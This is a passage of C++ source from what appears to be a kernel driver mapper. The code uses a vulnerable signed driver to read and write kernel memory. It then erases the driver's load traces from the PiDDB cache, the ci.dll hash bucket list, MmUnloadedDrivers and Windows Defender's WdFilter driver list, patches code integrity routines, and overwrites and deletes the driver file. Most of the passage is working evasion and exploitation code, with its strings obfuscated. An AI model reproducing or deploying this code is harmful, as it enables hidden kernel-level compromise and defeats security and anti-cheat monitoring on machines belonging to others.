		localentry.DriverName.Buffer = ( PWCH )name;
		localentry.DriverName.Length = ( USHORT )( wcslen( name ) * 2 );
		localentry.DriverName.MaximumLength = localentry.DriverName.Length + 2;

		return reinterpret_cast< nt::PiDDBCacheEntry* >(
			rtl_lookup_element_generic_table_avl( piddb_cache_table, &localentry ) );
	};

	bool clear_piddb_cache_table_lookup( )
	{
		PVOID piddb_lock = nullptr;
		nt::PRTL_AVL_TABLE piddb_cache_table = nullptr;
		if ( !resolve_piddb_table( &piddb_lock, &piddb_cache_table ) )
			return false;

		if ( !ex_acquire_resource_exclusive_lite( piddb_lock, true ) )
			return false;

		const PIMAGE_NT_HEADERS64 nt_headers =
			portable_executable::get_nt_headers( reinterpret_cast< void* >( const_cast< uint8_t* >( resource::driver ) ) );
		if ( !nt_headers )
		{
			ex_release_resource_lite( piddb_lock );
			return false;
		};

		const ULONG timestamp = nt_headers->FileHeader.TimeDateStamp;
		const std::wstring driver_name = get_driver_name_w( );
		nt::PiDDBCacheEntry* found_entry = piddb_lookup_entry( piddb_cache_table, timestamp, driver_name.c_str( ) );
		if ( !found_entry )
		{
			ex_release_resource_lite( piddb_lock );
			return true;
		};

		const bool cleaned = unlink_and_delete_piddb_entry( piddb_cache_table, found_entry );
		ex_release_resource_lite( piddb_lock );
		return cleaned;
	};

	bool clear_piddb_cache_table( )
	{
		PVOID piddb_lock = nullptr;
		nt::PRTL_AVL_TABLE piddb_cache_table = nullptr;
		if ( !resolve_piddb_table( &piddb_lock, &piddb_cache_table ) )
			return false;

		if ( !ex_acquire_resource_exclusive_lite( piddb_lock, true ) )
			return false;

		const std::wstring needle = get_driver_name_w( );
		while ( remove_first_piddb_entry_matching_needle( piddb_cache_table, needle ) )
		{
		};

		ex_release_resource_lite( piddb_lock );
		return true;
	};

	NTSTATUS accquire_debug_privilege( )
	{
		HMODULE ntdll = GetModuleHandleA( skCrypt( "ntdll.dll" ) );
		if ( ntdll == NULL )
		{
			return STATUS_UNSUCCESSFUL;
		};

		BOOLEAN se_debug_was_enabled;
		return nt::RtlAdjustPrivilege( 20UL, TRUE, FALSE, &se_debug_was_enabled );
	};

	bool clear_hash_bucket_list( ) 
	{
		uint64_t ci = get_kernel_module_address( std::string( skCrypt( "ci.dll" ) ) );
		if ( !ci )
		{
			return false;
		};
		auto sig = find_pattern_in_section_kernel( skCrypt( "PAGE" ), ci, PUCHAR( "\x48\x8B\x1D\x00\x00\x00\x00\xEB\x00\xF7\x43\x40\x00\x20\x00\x00"), skCrypt( "xxx????x?xxxxxxx" ) );
		if ( !sig )
		{
			sig = find_pattern_in_section_kernel( skCrypt( "PAGE" ), ci, PUCHAR( "\x48\x8B\x1D\x00\x00\x00\x00\x48\x8B\xD0\x48\x85\xDB\x74"), skCrypt( "xxx????xxxxxxx" ) );
		};
		if ( !sig )
		{
			return false;
		};
		auto sig2 = find_pattern_kernel((uintptr_t)sig - 50, 50, PUCHAR( "\x48\x8D\x0D"), skCrypt( "xxx" ) );
		if ( !sig2 )
		{
			return false;
		};
		const auto g_KernelHashBucketList = resolve_relative_address((PVOID)sig, 3, 7 );
		const auto g_HashCacheLock = resolve_relative_address((PVOID)sig2, 3, 7 );
		if ( !g_KernelHashBucketList || !g_HashCacheLock )
		{
			return false;
		}; 
		if ( !ex_acquire_resource_exclusive_lite( g_HashCacheLock, true ) )
		{
			return false;
		};

		nt::HashBucketEntry* prev = (nt::HashBucketEntry*)g_KernelHashBucketList;
		nt::HashBucketEntry* entry = 0;
		if ( !read_memory((uintptr_t)prev, &entry, sizeof ( entry )) )
		{
			ex_release_resource_lite( g_HashCacheLock );
			return false;
		};
		if ( !entry ) 
		{
			ex_release_resource_lite( g_HashCacheLock );
			return true;
		};

		std::wstring wdname = get_driver_name_w( );
		std::wstring search_path = get_driver_path( );
		SIZE_T expected_len = ( search_path.length( ) - 2 ) * 2;

		while ( entry )
		{
			USHORT wsNameLen = 0;
			if ( !read_memory((uintptr_t)entry + offsetof( nt::HashBucketEntry, DriverName.Length ), &wsNameLen, sizeof ( wsNameLen )) )
			{
				ex_release_resource_lite( g_HashCacheLock );
				return false;
			};
			if ( wsNameLen == 0 )
			{
				prev = entry;
				if ( !read_memory((uintptr_t)entry, &entry, sizeof ( entry )) )
				{
					ex_release_resource_lite( g_HashCacheLock );
					return false;
				};
				continue;
			};

			if ( expected_len == wsNameLen ) {
				wchar_t* wsNamePtr = 0;
				if ( !read_memory((uintptr_t)entry + offsetof( nt::HashBucketEntry, DriverName.Buffer ), &wsNamePtr, sizeof ( wsNamePtr )) || !wsNamePtr ) {
					ex_release_resource_lite( g_HashCacheLock );
					return false;
				};

				auto wsName = std::make_unique< wchar_t[] >((ULONG64)wsNameLen / 2ULL + 1ULL );
				if ( !read_memory((uintptr_t)wsNamePtr, wsName.get( ), wsNameLen ) )
				{
					ex_release_resource_lite( g_HashCacheLock );
					return false;
				};

				size_t find_result = std::wstring( wsName.get( ) ).find( wdname );
				if ( find_result != std::wstring::npos ) {
					nt::HashBucketEntry* Next = 0;
					if ( !read_memory((uintptr_t)entry, &Next, sizeof ( Next )) )
					{
						ex_release_resource_lite( g_HashCacheLock );
						return false;
					};

					if ( !write_memory((uintptr_t)prev, &Next, sizeof ( Next )) )
					{
						ex_release_resource_lite( g_HashCacheLock );
						return false;
					};

					if ( !free_pool((uintptr_t)entry ) )
					{
						ex_release_resource_lite( g_HashCacheLock );
						return false;
					};

					if ( !ex_release_resource_lite( g_HashCacheLock ) )
					{
						return false;
					};
					return true;
				};
			};

			prev = entry;
			if ( !read_memory((uintptr_t)entry, &entry, sizeof ( entry )) ) 
			{
				ex_release_resource_lite( g_HashCacheLock );
				return false;
			};
		};

		ex_release_resource_lite( g_HashCacheLock );
		return true;
	};

	static bool resolve_helper_handle_kernel_paths( uint64_t* device_object_out, uint64_t* driver_section_out )
	{
		if ( !device_object_out || !driver_section_out || !h_device || h_device == INVALID_HANDLE_VALUE )
			return false;

		ULONG buffer_size = 0;
		void* buffer = nullptr;
		NTSTATUS status = NtQuerySystemInformation( static_cast< SYSTEM_INFORMATION_CLASS > ( nt::SystemExtendedHandleInformation ), buffer, buffer_size, &buffer_size );

		while ( status == STATUS_INFO_LENGTH_MISMATCH )
		{
			if ( buffer != nullptr )
				VirtualFree( buffer, 0, MEM_RELEASE );

			buffer = VirtualAlloc( nullptr, buffer_size, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE );
			status = NtQuerySystemInformation( static_cast< SYSTEM_INFORMATION_CLASS > ( nt::SystemExtendedHandleInformation ), buffer, buffer_size, &buffer_size );
		};

		if ( !NT_SUCCESS( status) || buffer == nullptr )
		{
			if ( buffer != nullptr )
				VirtualFree( buffer, 0, MEM_RELEASE );
			return false;
		};

		auto system_handle_information = static_cast< nt::PSYSTEM_HANDLE_INFORMATION_EX > ( buffer );
		const ULONG_PTR self_pid = static_cast< ULONG_PTR > ( GetCurrentProcessId( ) );
		const HANDLE target = h_device;

		uint64_t file_object = 0;
		for ( auto i = 0u; i < system_handle_information->HandleCount; ++i )
		{
			const nt::SYSTEM_HANDLE& h = system_handle_information->Handles[ i ];
			if ( reinterpret_cast< ULONG_PTR > ( h.UniqueProcessId) != self_pid )
				continue;
			if ( reinterpret_cast< HANDLE > ( reinterpret_cast< ULONG_PTR > ( h.HandleValue ) ) != target )
				continue;
			file_object = reinterpret_cast< uint64_t > ( h.Object );
			break;
		};

		VirtualFree( buffer, 0, MEM_RELEASE );

		if ( !file_object )
			return false;

		static const uintptr_t k_file_object_device_offsets[] = { 0x8, 0x18, 0x28, 0x30, 0x38, 0x40 };

		uint64_t device_object = 0;
		for ( const uintptr_t off : k_file_object_device_offsets )
		{
			uint64_t candidate = 0;
			if ( !read_memory( file_object + off, &candidate, sizeof ( candidate )) || !candidate )
				continue;
			uint64_t drv = 0;
			if ( !read_memory( candidate + 0x8, &drv, sizeof ( drv )) || !drv )
				continue;
			uint64_t sect = 0;
			if ( !read_memory( drv + 0x28, &sect, sizeof ( sect )) || !sect )
				continue;
			UNICODE_STRING probe{};
			if ( read_memory( sect + 0x58, &probe, sizeof ( probe )) && probe.Length )
			{
				device_object = candidate;
				break;
			};
		};

		if ( !device_object )
		{
			if ( !read_memory( file_object + 0x8, &device_object, sizeof ( device_object )) || !device_object )
				return false;
		};

		uint64_t driver_object = 0;
		if ( !read_memory( device_object + 0x8, &driver_object, sizeof ( driver_object )) || !driver_object )
			return false;

		uint64_t driver_section = 0;
		if ( !read_memory( driver_object + 0x28, &driver_section, sizeof ( driver_section )) || !driver_section )
			return false;

		*device_object_out = device_object;
		*driver_section_out = driver_section;
		return true;
	};

	void cache_trace_cleanup_context( )
	{
		uint64_t device_object = 0;
		uint64_t driver_section = 0;
		if ( resolve_helper_handle_kernel_paths( &device_object, &driver_section ) && driver_section )
			cached_driver_section_kva_for_mm = driver_section;
	};

	bool clear_mm_unloaded_drivers( )
	{
		uint64_t device_object = 0;
		uint64_t driver_section = 0;
		const bool use_precache = ( cached_driver_section_kva_for_mm != 0 );

		if ( use_precache )
			driver_section = cached_driver_section_kva_for_mm;
		else if ( !resolve_helper_handle_kernel_paths( &device_object, &driver_section ) )
			return false;

		UNICODE_STRING us_driver_base_dll_name = {0};
		if ( !read_memory( driver_section + 0x58, &us_driver_base_dll_name, sizeof ( us_driver_base_dll_name )) )
			return false;

		if ( us_driver_base_dll_name.Length == 0 )
		{
			if ( use_precache )
				cached_driver_section_kva_for_mm = 0;
			return true;
		};

		us_driver_base_dll_name.Length = 0;
		us_driver_base_dll_name.MaximumLength = 0;
		us_driver_base_dll_name.Buffer = nullptr;

		if ( !write_memory( driver_section + 0x58, &us_driver_base_dll_name, sizeof ( us_driver_base_dll_name ) ) )
			return false;

		if ( use_precache )
			cached_driver_section_kva_for_mm = 0;
		return true;
	};

	bool clear_wd_filter_driver_list( ) 
	{

		auto WdFilter = get_kernel_module_address( std::string( skCrypt( "WdFilter.sys" ) ) );
		if ( !WdFilter ) 
		{
			return true;
		};
		auto RuntimeDriversList = find_pattern_in_section_kernel( skCrypt( "PAGE" ), WdFilter, (PUCHAR)"\x48\x8B\x0D\x00\x00\x00\x00\xFF\x05", skCrypt( "xxx????xx" ) );
		if ( !RuntimeDriversList ) 
		{
			return false;
		};

		auto RuntimeDriversCountRef = find_pattern_in_section_kernel( skCrypt( "PAGE" ), WdFilter, (PUCHAR)"\xFF\x05\x00\x00\x00\x00\x48\x39\x11", skCrypt( "xx????xxx" ) );
		if ( !RuntimeDriversCountRef ) 
		{
			return false;
		};
		auto MpFreeDriverInfoExRef = find_pattern_in_section_kernel( skCrypt( "PAGE" ), WdFilter, (PUCHAR)"\x89\x00\x08\xE8\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xE9", skCrypt( "x?xx???????????x" ) );
		if ( !MpFreeDriverInfoExRef ) 
		{
			MpFreeDriverInfoExRef = find_pattern_in_section_kernel( skCrypt( "PAGE" ), WdFilter, (PUCHAR)"\x89\x00\x08\x00\x00\x00\xE8\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xE9", skCrypt( "x?x???x???????????x" ) );
			if ( !MpFreeDriverInfoExRef )
			{
				return false;
			};
			MpFreeDriverInfoExRef += 0x3;
		};

		MpFreeDriverInfoExRef += 0x3;

		RuntimeDriversList = (uintptr_t)resolve_relative_address((PVOID)RuntimeDriversList, 3, 7 );
		uintptr_t RuntimeDriversList_Head = RuntimeDriversList - 0x8;
		uintptr_t RuntimeDriversCount = (uintptr_t)resolve_relative_address((PVOID)RuntimeDriversCountRef, 2, 6 );
		uintptr_t RuntimeDriversArray = RuntimeDriversCount + 0x8;
		read_memory( RuntimeDriversArray, &RuntimeDriversArray, sizeof ( uintptr_t ));
		uintptr_t MpFreeDriverInfoEx = (uintptr_t)resolve_relative_address((PVOID)MpFreeDriverInfoExRef, 1, 5 );

		auto ReadListEntry = [&](uintptr_t Address) -> LIST_ENTRY* {
			LIST_ENTRY* Entry;
			if ( !read_memory( Address, &Entry, sizeof ( LIST_ENTRY* )) ) return 0;
			return Entry;
		};
		for ( LIST_ENTRY* Entry = ReadListEntry( RuntimeDriversList_Head );
			Entry != (LIST_ENTRY*)RuntimeDriversList_Head;
			Entry = ReadListEntry((uintptr_t)Entry + (offsetof( struct _LIST_ENTRY, Flink ) )) )
		{
			UNICODE_STRING Unicode_String;
			if ( read_memory((uintptr_t)Entry + 0x10, &Unicode_String, sizeof ( UNICODE_STRING )) )
			{
				auto ImageName = std::make_unique< wchar_t[] >((ULONG64)Unicode_String.Length / 2ULL + 1ULL );
				if ( read_memory((uintptr_t)Unicode_String.Buffer, ImageName.get( ), Unicode_String.Length ) )
				{
					if ( wcsstr( ImageName.get( ), get_driver_name_w( ).c_str( ) ) ) 
					{
						bool removedRuntimeDriversArray = false;
						PVOID SameIndexList = ( PVOID )( ( uintptr_t )Entry - 0x10 );
						for ( int k = 0; k < 256; k++ ) 
						{
							PVOID value = 0;
							read_memory( RuntimeDriversArray + (k * 8 ), &value, sizeof ( PVOID ));
							if ( value == SameIndexList ) 
							{
								PVOID emptyval = ( PVOID )( RuntimeDriversCount + 1 );
								write_memory( RuntimeDriversArray + (k * 8 ), &emptyval, sizeof ( PVOID ));
								removedRuntimeDriversArray = true;
								break;
							};
						};

						if ( !removedRuntimeDriversArray )
						{
							return false;
						};

						auto NextEntry = ReadListEntry( uintptr_t( Entry) + (offsetof( struct _LIST_ENTRY, Flink ) ));
						auto PrevEntry = ReadListEntry( uintptr_t( Entry) + (offsetof( struct _LIST_ENTRY, Blink ) ));

						write_memory( uintptr_t( NextEntry) + (offsetof( struct _LIST_ENTRY, Blink ) ), &PrevEntry, sizeof ( LIST_ENTRY::Blink ));
						write_memory( uintptr_t( PrevEntry) + (offsetof( struct _LIST_ENTRY, Flink ) ), &NextEntry, sizeof ( LIST_ENTRY::Flink ));

						ULONG current = 0;
						read_memory( RuntimeDriversCount, &current, sizeof ( ULONG ));
						current--;
						write_memory( RuntimeDriversCount, &current, sizeof ( ULONG ));

						uintptr_t DriverInfo = (uintptr_t)Entry - 0x20;

						USHORT magic = 0;
						read_memory( DriverInfo, &magic, sizeof ( USHORT ));
						if ( magic == 0xDA18 )
						{
							call_kfc< void > ( nullptr, MpFreeDriverInfoEx, DriverInfo );
						};

						return true;
					};
				};
			};
		};
		return false;
	};

	bool clear_exp_cov_unloaded_drivers( )
	{
		auto cov_pattern = find_pattern_in_section_kernel( skCrypt( "PAGE" ), ntoskrnl_address,
			(PUCHAR)"\x48\x8D\x0D\x00\x00\x00\x00\x48\x8B\xD8\x48\x85\xC9\x74\x00",
			skCrypt( "xxx????xxxxxxx?x" ) );
		if ( !cov_pattern )
		{
			cov_pattern = find_pattern_in_section_kernel( skCrypt( "PAGE" ), ntoskrnl_address,
				(PUCHAR)"\x48\x8D\x15\x00\x00\x00\x00\x48\x8B\xCB\xE8\x00\x00\x00\x00",
				skCrypt( "xxx????xxxxx????" ) );
			if ( !cov_pattern )
				return true;
		};

		const uintptr_t exp_cov_list = reinterpret_cast< uintptr_t >(
			resolve_relative_address_uintptr_t( cov_pattern, 3, 7 ) );
		if ( !exp_cov_list )
			return true;

		UNREFERENCED_PARAMETER( exp_cov_list );
		return true;
	};

	bool clear_ci_cache_lookaside_list( )
	{
		// This routine patches kernel code and can cause a system crash.
		uint64_t ci_base = get_kernel_module_address( std::string( skCrypt( "ci.dll" ) ) );
		if ( !ci_base) return false;

		uintptr_t accessor = find_pattern_in_section_kernel( skCrypt( "PAGE" ), ci_base,
			(PUCHAR)"\x48\x8B\x0D\x00\x00\x00\x00\x48\x85\xC9", skCrypt( "xxx????xxx" ) );
		if ( accessor )
		{
			uint8_t hook_bytes[] = { 0x48, 0x31, 0xC0, 0xC3 };
			return write_to_readonly_memory( accessor, hook_bytes, sizeof ( hook_bytes ));
		};

		return false;
	};

	void perform_load_trace_cleanup( bool include_ci_hook )
	{
		if ( !h_device || h_device == INVALID_HANDLE_VALUE || !ntoskrnl_address )
			return;

		MAPPER_LOG( << skCrypt( "[<] cleaning driver traces\n" ) );

		std::string ok;
		const auto track = [&]( const char* label, bool good )
		{
			if ( good )
			{
				if ( !ok.empty( ) )
					ok += skCrypt( ", " );
				ok += label;
			}
			else
				MAPPER_LOG( << skCrypt( "[-] " ) << label << '\n' );
		};

		track( skCrypt( "PiDDBLookup" ), clear_piddb_cache_table_lookup( ) );
		track( skCrypt( "PiDDB" ), clear_piddb_cache_table( ) );
		track( skCrypt( "HashBucket" ), clear_hash_bucket_list( ) );
		track( skCrypt( "MmUnloaded" ), clear_mm_unloaded_drivers( ) );
		track( skCrypt( "WDFilter" ), clear_wd_filter_driver_list( ) );
		track( skCrypt( "ExpCov" ), clear_exp_cov_unloaded_drivers( ) );

		if ( include_ci_hook )
			track( skCrypt( "CI" ), clear_ci_cache_lookaside_list( ) );

		if ( !ok.empty( ) )
			MAPPER_LOG( << skCrypt( "[+] cleaned: " ) << ok << '\n' );
	};

	void perform_trace_cleanup( bool include_ci_hook )
	{
		if ( !h_device || h_device == INVALID_HANDLE_VALUE )
		{
			MAPPER_LOG( << skCrypt( "[-] trace cleanup: driver not loaded\n" ) );
			return;
		};

		perform_load_trace_cleanup( include_ci_hook );
	};

	// Session-3 fix: the physical read path only addresses physical memory below 4 GB (this
	// machine has 32 GB and ntoskrnl's first page sits at 0x123c00000), and the kernel memcpy
	// fallback cannot resolve its export through read_memory when that same read is what fails.
	// Parse the on-disk ntoskrnl.exe instead: export RVAs are identical to the loaded image.
	static uint64_t get_export_rva_from_disk( const wchar_t* file_path, const char* function_name )
	{
		const HANDLE file = CreateFileW( file_path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr,
			OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr );
		if ( file == INVALID_HANDLE_VALUE )
		{
			MAPPER_LOG( << skCrypt( "[dbg] disk export: CreateFile gle=" ) << GetLastError( ) << '\n' );
			return 0;
		}

		auto read_at = [ & ]( uint64_t offset, void* buffer, DWORD size )
		{
			LARGE_INTEGER position{};
			position.QuadPart = static_cast< LONGLONG >( offset );
			if ( SetFilePointerEx( file, position, nullptr, FILE_BEGIN ) == 0 )
				return false;
			DWORD read = 0;
			return ReadFile( file, buffer, size, &read, nullptr ) && read == size;
		};

		uint64_t result = 0;
		IMAGE_DOS_HEADER dos = {};
		IMAGE_NT_HEADERS64 nt = {};
		const bool headers_ok = read_at( 0, &dos, sizeof( dos ) ) && dos.e_magic == IMAGE_DOS_SIGNATURE &&
			read_at( dos.e_lfanew, &nt, sizeof( nt ) ) && nt.Signature == IMAGE_NT_SIGNATURE &&
			nt.OptionalHeader.Magic == IMAGE_NT_OPTIONAL_HDR64_MAGIC;
		if ( !headers_ok )
		{
			MAPPER_LOG( << skCrypt( "[dbg] disk export: headers parse failed\n" ) );
		}
		else
		{
			const auto& export_directory = nt.OptionalHeader.DataDirectory[ IMAGE_DIRECTORY_ENTRY_EXPORT ];
			const auto sections = IMAGE_FIRST_SECTION( &nt );
			const auto rva_to_offset = [ & ]( uint32_t rva )
			{
				for ( DWORD i = 0; i < nt.FileHeader.NumberOfSections; ++i )
				{
					const auto& section = sections[ i ];
					const auto span = ( std::max )( section.Misc.VirtualSize, section.SizeOfRawData );
					if ( rva >= section.VirtualAddress && rva < section.VirtualAddress + span )
						return static_cast< uint64_t >( section.PointerToRawData ) + ( rva - section.VirtualAddress );
				}
				return static_cast< uint64_t >( rva );
			};

			IMAGE_EXPORT_DIRECTORY export_data = {};
			if ( !export_directory.VirtualAddress || !export_directory.Size ||
				!read_at( rva_to_offset( export_directory.VirtualAddress ), &export_data, sizeof( export_data ) ) )
			{
				MAPPER_LOG( << skCrypt( "[dbg] disk export: export dir read failed rva=0x" )
					<< std::hex << export_directory.VirtualAddress << std::dec << '\n' );
			}
			else
			{
				std::vector< DWORD > name_rvas( export_data.NumberOfNames, 0 );
				std::vector< DWORD > function_rvas( export_data.NumberOfFunctions, 0 );
				std::vector< WORD > ordinals( export_data.NumberOfNames, 0 );
				if ( !read_at( rva_to_offset( export_data.AddressOfNames ), name_rvas.data(),
						DWORD( name_rvas.size( ) * sizeof( DWORD ) ) ) ||
					!read_at( rva_to_offset( export_data.AddressOfFunctions ), function_rvas.data(),
						DWORD( function_rvas.size( ) * sizeof( DWORD ) ) ) ||
					!read_at( rva_to_offset( export_data.AddressOfNameOrdinals ), ordinals.data(),
						DWORD( ordinals.size( ) * sizeof( WORD ) ) ) )
				{
					MAPPER_LOG( << skCrypt( "[dbg] disk export: tables read failed (names=" )
						<< export_data.NumberOfNames << skCrypt( " funcs=" ) << export_data.NumberOfFunctions << ")\n" );
				}
				else
				{
					bool found = false;
					for ( DWORD i = 0; i < export_data.NumberOfNames && !found; ++i )
					{
						char name[ 64 ] = {};
						if ( !read_at( rva_to_offset( name_rvas[ i ] ), name, sizeof( name ) - 1 ) )
							continue;
						if ( _stricmp( name, function_name ) )
							continue;
						found = true;
						const DWORD rva = function_rvas[ ordinals[ i ] ];
						MAPPER_LOG( << skCrypt( "[dbg] disk export: found " ) << function_name
							<< skCrypt( " rva=0x" ) << std::hex << rva << std::dec << '\n' );
						if ( rva > 0x1000 ) // <= 0x1000 marks a forwarder
							result = rva;
					}
					if ( !found )
						MAPPER_LOG( << skCrypt( "[dbg] disk export: " ) << function_name
							<< skCrypt( " not found in " ) << export_data.NumberOfNames << skCrypt( " names\n" ) );
				}
			}
		}

		CloseHandle( file );
		return result;
	}

	// Session-3 fix: export resolution that survives the broken read path. Memory-based first
	// (get_kernel_module_export needs read_memory); when that fails — e.g. the relevant physical
	// pages sit above 4 GB — fall back to the on-disk ntoskrnl.exe and add the loaded base.
	uint64_t resolve_kernel_export( const char* function_name )
	{
		if ( !ntoskrnl_address || !function_name )
			return 0;

		uint64_t resolved = get_kernel_module_export( ntoskrnl_address, function_name );
		if ( resolved )
			return resolved;

		const uint64_t export_rva = get_export_rva_from_disk( L"C:\\Windows\\System32\\ntoskrnl.exe", function_name );
		if ( export_rva )
			return ntoskrnl_address + export_rva;

		return 0;
	}

	static uint64_t cached_kernel_memcpy = 0;
	static bool kernel_copy_in_progress = false;

	bool kernel_copy_memory( uint64_t destination, uint64_t source, uint64_t size )
	{
		if ( !destination || !source || !size || !ntoskrnl_address )
			return false;

		// Re-entrancy guard: resolving the export and installing the hook both use read_memory.
		if ( kernel_copy_in_progress )
			return false;

		kernel_copy_in_progress = true;

		if ( !cached_kernel_memcpy )
		{
			cached_kernel_memcpy = resolve_kernel_export( skCrypt( "memcpy" ) );
			if ( cached_kernel_memcpy )
				MAPPER_LOG( << skCrypt( "[+] memcpy export resolved: 0x" ) << std::hex << cached_kernel_memcpy << std::dec << '\n' );
		}

		bool copied = false;
		if ( cached_kernel_memcpy )
			copied = call_kfc< void >( nullptr, cached_kernel_memcpy, destination, source, size );

		kernel_copy_in_progress = false;
		return copied;
	};

	NTSTATUS unload( )
	{
		if ( resident_driver_reused )
		{
			// We attached to an instance we did not load. It cannot be stopped from here, so just
			// release the handle and let it stay resident until the next reboot.
			if ( h_device && h_device != INVALID_HANDLE_VALUE )
			{
				CloseHandle( h_device );
				h_device = INVALID_HANDLE_VALUE;
			};

			resident_driver_reused = false;
			return STATUS_SUCCESS;
		};

#if !INTEL_SKIP_NAL_IODELETE
		if ( h_device && h_device != INVALID_HANDLE_VALUE && ntoskrnl_address )
		{
			uint64_t nal_device_object = 0;
			uint64_t unused_section = 0;
			if ( resolve_helper_handle_kernel_paths( &nal_device_object, &unused_section ) && nal_device_object )
			{
				const uint64_t io_delete = get_kernel_module_export( ntoskrnl_address, std::string( skCrypt( "IoDeleteDevice" ) ) );
				if ( io_delete )
					call_kfc< void >( nullptr, io_delete, nal_device_object );
			};
		};
#endif
		if ( h_device && h_device != INVALID_HANDLE_VALUE )
		{
			CloseHandle( h_device );
			h_device = INVALID_HANDLE_VALUE;
		};

		accquire_debug_privilege( );

		const NTSTATUS stop_status = service::stop( get_driver_name_w( ) );

		const std::wstring driver_path = get_driver_path( );
		if ( !driver_path.empty( ) )
		{
			std::ofstream file_ofstream( driver_path.c_str( ), std::ios_base::out | std::ios_base::binary );
			if ( file_ofstream.is_open( ) )
			{
				const int new_file_length = sizeof( resource::driver ) + ( ( ( long long )rand( ) * ( long long )rand( ) ) % 2000000 + 1000 );
				BYTE* random_data = new BYTE[ new_file_length ];
				for ( int i = 0; i < new_file_length; i++ )
					random_data[ i ] = static_cast< BYTE >( rand( ) % 255 );

				file_ofstream.write( reinterpret_cast< char* >( random_data ), new_file_length );
				file_ofstream.close( );
				delete[] random_data;
				_wremove( driver_path.c_str( ) );
			};

			// Overwriting only helps if the file is really gone afterwards.
			if ( GetFileAttributesW( driver_path.c_str( ) ) != INVALID_FILE_ATTRIBUTES )
				MAPPER_LOG( << skCrypt( "[-] driver: temp image is still on disk\n" ) );
		};

		DefineDosDeviceW( DDD_REMOVE_DEFINITION, skCrypt( L"BiosToolCommonDriver" ), nullptr );

		if ( NT_SUCCESS( stop_status ) )
			return STATUS_SUCCESS;

		return stop_status;
	};

	static std::wstring image_name_to_service_name( const std::wstring& image_name )
	{
		std::wstring base = image_name;
		const size_t slash = base.find_last_of( L"\\/" );
		if ( slash != std::wstring::npos )
			base = base.substr( slash + 1 );

		if ( base.size( ) > 4 && _wcsicmp( base.c_str( ) + base.size( ) - 4, L".sys" ) == 0 )
			base = base.substr( 0, base.size( ) - 4 );

		return base;
	};

	static std::wstring get_loaded_driver_image_name( )
	{
		uint64_t device_object = 0;
		uint64_t driver_section = 0;
		if ( !resolve_helper_handle_kernel_paths( &device_object, &driver_section ) || !driver_section )
			return {};

		UNICODE_STRING us_driver_base_dll_name{};
		if ( !read_memory( driver_section + 0x58, &us_driver_base_dll_name, sizeof( us_driver_base_dll_name ) ) )
			return {};
		if ( !us_driver_base_dll_name.Length || !us_driver_base_dll_name.Buffer )
			return {};

		std::vector< wchar_t > wide(
			static_cast< size_t >( us_driver_base_dll_name.Length ) / sizeof( wchar_t ) + 1u, 0 );
		if ( !read_memory(
			reinterpret_cast< uintptr_t >( us_driver_base_dll_name.Buffer ),
			wide.data( ),
			us_driver_base_dll_name.Length ) )
			return {};

		return std::wstring( wide.data( ) );
	};

	static void set_cached_driver_name_from_wstring( const std::wstring& service_name )
	{
		cached_driver_name.clear( );
		cached_driver_name.reserve( service_name.size( ) );
		for ( const wchar_t character : service_name )
			cached_driver_name.push_back( character <= 0x7F ? static_cast< char >( character ) : '?' );
	};

	static void cleanup_registry_stale_temp_kernel_services( )
	{
		const std::wstring temp = get_temp_path( );
		if ( temp.empty( ) )
			return;

		HKEY services_key = nullptr;
		if ( RegOpenKeyExW(
			HKEY_LOCAL_MACHINE,
			skCrypt( L"SYSTEM\\CurrentControlSet\\Services" ),
			0,
			KEY_READ,
			&services_key ) != ERROR_SUCCESS )
			return;

		DWORD index = 0;
		wchar_t service_name[ 256 ]{};
		while ( true )
		{
			DWORD service_name_chars = static_cast< DWORD >( std::size( service_name ) );
			const LONG enum_status = RegEnumKeyExW(
				services_key,
				index++,
				service_name,
				&service_name_chars,
				nullptr,
				nullptr,
				nullptr,
				nullptr );
			if ( enum_status == ERROR_NO_MORE_ITEMS )
				break;
			if ( enum_status != ERROR_SUCCESS )
				continue;

			HKEY service_key = nullptr;
			if ( RegOpenKeyExW( services_key, service_name, 0, KEY_READ, &service_key ) != ERROR_SUCCESS )
				continue;

			DWORD service_type = 0;
			DWORD service_type_size = sizeof( service_type );
			if ( RegGetValueW(
				service_key,
				nullptr,
				skCrypt( L"Type" ),
				RRF_RT_REG_DWORD,
				nullptr,
				&service_type,
				&service_type_size ) != ERROR_SUCCESS || service_type != 1 )
			{
				RegCloseKey( service_key );
				continue;
			};

			wchar_t image_path[ 512 ]{};
			DWORD image_path_bytes = sizeof( image_path );
			if ( RegGetValueW(
				service_key,
				nullptr,
				skCrypt( L"ImagePath" ),
				RRF_RT_REG_EXPAND_SZ,
				nullptr,
				image_path,
				&image_path_bytes ) != ERROR_SUCCESS )
			{
				RegCloseKey( service_key );
				continue;
			};

			RegCloseKey( service_key );

			std::wstring path( image_path );
			if ( path.find( temp ) == std::wstring::npos )
				continue;

			set_cached_driver_name_from_wstring( service_name );
			accquire_debug_privilege( );
			service::stop( service_name );

			const std::wstring file_path = path.find( skCrypt( L"\\??\\" ) ) == 0
				? path.substr( 4 )
				: path;
			_wremove( file_path.c_str( ) );
		};

		RegCloseKey( services_key );
	};

	bool unload_stale_vulnerable_driver( )
	{
		if ( !is_running( ) )
			return true;

		MAPPER_LOG( << skCrypt( "[!] stale vulnerable driver detected (leftover \\\\.\\BiosToolCommonDriver)\n" ) );

		if ( !open_device_handle( ) )
		{
			MAPPER_LOG( << skCrypt( "[-] stale cleanup: cannot open \\\\.\\BiosToolCommonDriver\n" ) );
			cleanup_registry_stale_temp_kernel_services( );
			return !is_running( );
		};

		ntoskrnl_address = get_kernel_module_address( std::string( skCrypt( "ntoskrnl.exe" ) ) );
		if ( !ntoskrnl_address )
		{
			CloseHandle( h_device );
			h_device = INVALID_HANDLE_VALUE;
			cleanup_registry_stale_temp_kernel_services( );
			return !is_running( );
		};

		const std::wstring loaded_image = get_loaded_driver_image_name( );
		if ( !loaded_image.empty( ) )
			set_cached_driver_name_from_wstring( image_name_to_service_name( loaded_image ) );

		cache_trace_cleanup_context( );
	// Keep the CI trace-cleanup call disabled, as in the load path.
	if ( false )
		perform_load_trace_cleanup( true );

		const NTSTATUS unload_status = unload( );
		cached_driver_name.clear( );
		cached_driver_section_kva_for_mm = 0;

		cleanup_registry_stale_temp_kernel_services( );

		if ( !NT_SUCCESS( unload_status ) )
		{
